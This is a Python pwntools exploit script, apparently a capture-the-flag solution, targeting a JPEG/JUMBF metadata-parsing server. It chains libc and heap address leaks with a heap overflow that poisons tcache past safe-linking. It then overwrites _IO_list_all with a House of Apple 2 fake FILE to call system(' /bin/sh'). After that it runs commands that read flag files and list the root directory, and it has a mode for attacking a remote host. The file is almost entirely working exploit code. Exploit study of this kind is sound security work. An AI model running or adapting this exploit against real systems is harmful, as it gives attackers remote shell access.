#!/usr/bin/env python3
"""Full exploit: leaks -> House of Apple 2 fake FILE on heap -> poison _IO_list_all -> exit -> shell."""
import sys, os
sys.path.insert(0, os.path.dirname(__file__))
from pwn import *
import jumbf as J
context.arch = 'amd64'
context.log_level = 'info'
HERE = os.path.dirname(os.path.abspath(__file__))
BIN  = os.path.join(HERE, 'server_patched')
MODE = sys.argv[1] if len(sys.argv) > 1 else 'local'

# libc offsets (deb13u2; runtime-leak makes these ASLR-safe, only relative offsets matter)
OFF_MAIN_ARENA_FD = 0x1e5b20    # leaked unsorted fd = libc + this
OFF_SYSTEM        = 0x53110
OFF_IO_LIST_ALL   = 0x1e64c0
OFF_WFILE_JUMPS   = 0x1e4228
OFF_BINSH         = 0x1a5ea4

def protect(pos, ptr):  # safe-linking
    return (pos >> 12) ^ ptr

# ---------- JUMBF builders ----------
def noboxes(size):
    paylen = size - 8
    return b"\xFF\xD8" + b"\xFF\xFE" + J.u16(paylen+2) + b"\x00"*paylen + b"\xFF\xDA"

def jpeg_markers(*markers):
    return b"\xFF\xD8" + b"".join(markers) + b"\xFF\xDA"

def m_simple(box_length, en, toggles=0x00, tail=b""):
    desc = J.u32(box_length-8) + J.u32(J.T_JUMD) + bytes(J.UUID_JSON) + bytes([toggles])
    jumbf = J.u32(box_length) + J.u32(J.T_JUMB) + desc + tail
    return J.app11(jumbf, en=en, z=1, marker_len=2+2+2+4+len(jumbf))

def m_hashdata(box_length, en, data32):
    assert len(data32) == 32
    desc = J.u32(box_length-8) + J.u32(J.T_JUMD) + bytes(J.UUID_JSON) + bytes([0x08]) + data32
    jumbf = J.u32(box_length) + J.u32(J.T_JUMB) + desc
    return J.app11(jumbf, en=en, z=1)

def m_overflow_cfd(box_length, en, c_fd):
    desc = J.u32(box_length-8) + J.u32(J.T_JUMD) + bytes(J.UUID_JSON) + bytes([0x08])
    sup  = J.u32(box_length) + J.u32(J.T_JUMB) + desc          # 33 bytes
    ovf  = b"\x00"*(0x60-len(sup)) + p64(0) + p64(0x31) + p64(c_fd) + p64(0)
    jumbf = sup + ovf
    return J.app11(jumbf, en=en, z=1, marker_len=2+2+2+4+len(jumbf))

# A 0-box jpeg carrying `blob` inside a COM marker at IN_user + BLOB_IN_OFF (16-aligned, >16 so
# tcache fd/key on free don't clobber it). IN is freed to tcache after extraction but the blob
# (mid-chunk) persists until exit. _IO_list_all points here.
BLOB_IN_OFF = 0x30
def com_blob(blob):
    # jpeg: FFD8 FFFE u16(len) [pad to reach IN+BLOB_IN_OFF] blob FFDA
    pad = b"\x00" * (BLOB_IN_OFF - 6)     # SOI(2)+FFFE(2)+len(2)=6 bytes precede COM payload
    payload = pad + blob
    com = b"\xFF\xFE" + J.u16(len(payload) + 2) + payload
    return b"\xFF\xD8" + com + b"\xFF\xDA"

# ---------- House of Apple 2 fake FILE ----------
def fake_file(blob_addr, libc):
    # layout inside one blob: FILE @ +0x00, wide_data @ +0x100, wide_vtable @ +0x200
    W = blob_addr + 0x100
    V = blob_addr + 0x200
    f = bytearray(0x300)             # must cover V+0x68 (=0x268) for __doallocate=system
    def wq(off, val): f[off:off+8] = p64(val)
    f[0:8] = b" /bin/sh"            # _flags (also the command string for system(fp))
    wq(0x20, 0)                      # _IO_write_base
    wq(0x28, 1)                      # _IO_write_ptr (> base -> flush_all overflows)
    wq(0x68, 0)                      # _chain = 0
    wq(0x88, blob_addr + 0x40)       # _lock -> clean zero region inside blob (0x40..0x68)
    wq(0xa0, W)                      # _wide_data
    wq(0xc0, 0)                      # _mode = 0
    wq(0xd8, libc + OFF_WFILE_JUMPS) # vtable
    # wide_data (W): _IO_write_base(0x18)=0, _IO_buf_base(0x30)=0, _wide_vtable(0xe0)=V
    wq(0x100+0x18, 0)
    wq(0x100+0x30, 0)
    wq(0x100+0xe0, V)
    # wide_vtable (V): __doallocate at +0x68 = system
    wq(0x200+0x68, libc + OFF_SYSTEM)
    return bytes(f)

def send_jpeg(p, jpg):
    p.recvuntil(b'jpeg size> '); p.sendline(str(len(jpg)).encode())
    p.recvuntil(b'jpeg hex> '); p.send(jpg.hex().encode())

def grab_hash(out):
    import re
    m = re.search(rb"Hash\s+:\s+([0-9a-f]{64})", out)
    return bytes.fromhex(m.group(1).decode()) if m else None

# offsets from heap-leak DjDB to the poison-setup C chunk and to the blob input-buffer IN
# (deterministic; measured once via trace; ASLR-invariant)
DELTA_C  = 0x2c0   # c_user  = djdb + DELTA_C   (libc-first: 0x...1740 - 0x...1480)
DELTA_IN = 0x8e0   # blob_in = djdb + DELTA_IN  (libc-first: 0x...1d60 - 0x...1480)
BLOB_IN_OFF_TOTAL = BLOB_IN_OFF   # 0x30

def send_jpeg(p, jpg):
    p.recvuntil(b'jpeg size> '); p.sendline(str(len(jpg)).encode())
    p.recvuntil(b'jpeg hex> '); p.send(jpg.hex().encode())

# ---- leak builders (from the verified leak phase) ----
def leak_xl(xl_boxlen=0x38, idval=0x41414141):
    body = bytes(J.UUID_JSON) + bytes([0x0c]) + p32(idval)
    desc = J.u32(xl_boxlen-16) + J.u32(J.T_JUMD) + body
    sup  = J.u32(1) + J.u32(J.T_JUMB) + J.u64(xl_boxlen) + desc
    return J.jpeg(J.app11(sup))

def heapleak_jpeg():
    desc = J.u32(33-8) + J.u32(J.T_JUMD) + bytes(J.UUID_JSON) + bytes([0x08])
    return J.jpeg(J.app11(J.u32(33) + J.u32(J.T_JUMB) + desc))

def grab_hash(out):
    import re
    m = re.search(rb"Hash\s+:\s+([0-9a-f]{64})", out)
    return bytes.fromhex(m.group(1).decode()) if m else None

def leak_phase(p):
    # libc leak FIRST (pristine heap), then heap leak (validated working in test_libc.py)
    for s in (noboxes(0x800), noboxes(0xb8), noboxes(0x28), noboxes(0x18)):
        send_jpeg(p, s); p.recvuntil(b'done', timeout=4)
    send_jpeg(p, leak_xl()); h = grab_hash(p.recvuntil(b'done', timeout=4))
    if h is None:
        raise RuntimeError("libc leak hash not found")
    libc = None
    for off in range(0, 25):
        v = u64(h[off:off+8])
        base = v - OFF_MAIN_ARENA_FD
        if 0x700000000000 <= v <= 0x800000000000 and base & 0xfff == 0:
            libc = v - OFF_MAIN_ARENA_FD; break
    if libc is None:
        raise RuntimeError(f"libc leak pointer not found in hash {h.hex()}")
    send_jpeg(p, heapleak_jpeg()); h2 = grab_hash(p.recvuntil(b'done', timeout=4))
    if h2 is None:
        raise RuntimeError("heap leak hash not found")
    djdb = u64(h2[23:31]) - 0x18
    return libc, djdb

def exploit_phase(p, libc, c_user, blob):
    io_list_all = libc + OFF_IO_LIST_ALL
    # re-prime + fresh unsorted for the poison/blob
    for s in (noboxes(0x800), noboxes(0xb8), noboxes(0x18)):
        send_jpeg(p, s); p.recvuntil(b'done', timeout=4)
    # poison setup: [filler(0x30), bufA(0x70), C(0x30)] no-hash
    send_jpeg(p, jpeg_markers(m_simple(0x28,1,0), m_simple(0x68,2,0), m_simple(0x28,3,0)))
    p.recvuntil(b'done', timeout=4)
    # poison: write _IO_list_all = blob
    c_fd = protect(c_user, io_list_all)
    data = p64(blob) + p64(0)*3
    send_jpeg(p, jpeg_markers(m_overflow_cfd(0x68,1,c_fd), m_hashdata(0x68,2,data)))
    p.recvuntil(b'done', timeout=4)
    # blob: fake FILE inside IN at IN+BLOB_IN_OFF
    send_jpeg(p, com_blob(fake_file(blob, libc)))
    p.recvuntil(b'done', timeout=4)

def all_reqs_for_trace():
    # leak phase + exploit phase requests (placeholders for addr-dependent ones)
    # use the measured mtrace-run C (djdb 0x...1440 + DELTA_C 0x420 = 0x...1860) so poison
    # succeeds and the blob request (E6) runs -> lets us measure its IN address.
    cu = 0x555555601860
    io = 0x7fffff33e000 + OFF_IO_LIST_ALL
    reqs = [noboxes(0x800), noboxes(0xb8), noboxes(0x28), noboxes(0x18), leak_xl(),
            heapleak_jpeg(),
            noboxes(0x800), noboxes(0xb8), noboxes(0x18),
            jpeg_markers(m_simple(0x28,1,0), m_simple(0x68,2,0), m_simple(0x28,3,0)),
            jpeg_markers(m_overflow_cfd(0x68,1,protect(cu, io)), m_hashdata(0x68,2,p64(0x555555602000)+p64(0)*3)),
            com_blob(fake_file(0x555555602000, 0x7fffff33e000))]
    return reqs

if MODE == 'trace':
    inp = b""
    for j in all_reqs_for_trace(): inp += (str(len(j))+"\n").encode() + j.hex().encode()
    inp += b"\n0\n"
    open("/tmp/insploit.bin","wb").write(inp)
    print("wrote /tmp/insploit.bin")
else:
    if MODE == 'remote':
        host, port = sys.argv[2], int(sys.argv[3])
        p = remote(host, port)
    else:
        p = process([BIN])
    p.recvuntil(b'Validator ===')
    libc, djdb = leak_phase(p)
    log.info(f"libc={libc:#x} djdb={djdb:#x}")
    assert DELTA_C is not None and DELTA_IN is not None, "measure DELTA_C/DELTA_IN first"
    c_user = djdb + DELTA_C
    blob   = djdb + DELTA_IN + BLOB_IN_OFF_TOTAL
    log.info(f"c_user={c_user:#x} blob={blob:#x}")
    exploit_phase(p, libc, c_user, blob)
    log.info("trigger -> exit -> House of Apple 2 -> system(\" /bin/sh\")")
    p.recvuntil(b'jpeg size> '); p.sendline(b'0')
    try: p.recvuntil(b'goodbye', timeout=3)
    except EOFError: pass
    p.sendline(b'echo PWN_$((40+2)); id; cat /flag.txt 2>&1; cat flag.txt 2>&1; cat flag 2>&1; ls -la / 2>&1')
    out = p.recvrepeat(4)
    sys.stdout.buffer.write(out); sys.stdout.flush()
    import re
    m = re.search(rb'(grey\{[^}]*\}|gctf\{[^}]*\}|flag\{[^}]*\})', out, re.I)
    if m: log.success("FLAG: " + m.group(1).decode())
    elif b'PWN_42' in out: log.success("SHELL confirmed (PWN_42); flag not in /flag.txt — check ls output")
    else: log.failure("no shell output captured")
    if MODE == 'remote' and sys.stdin.isatty():
        p.interactive()
    p.close()
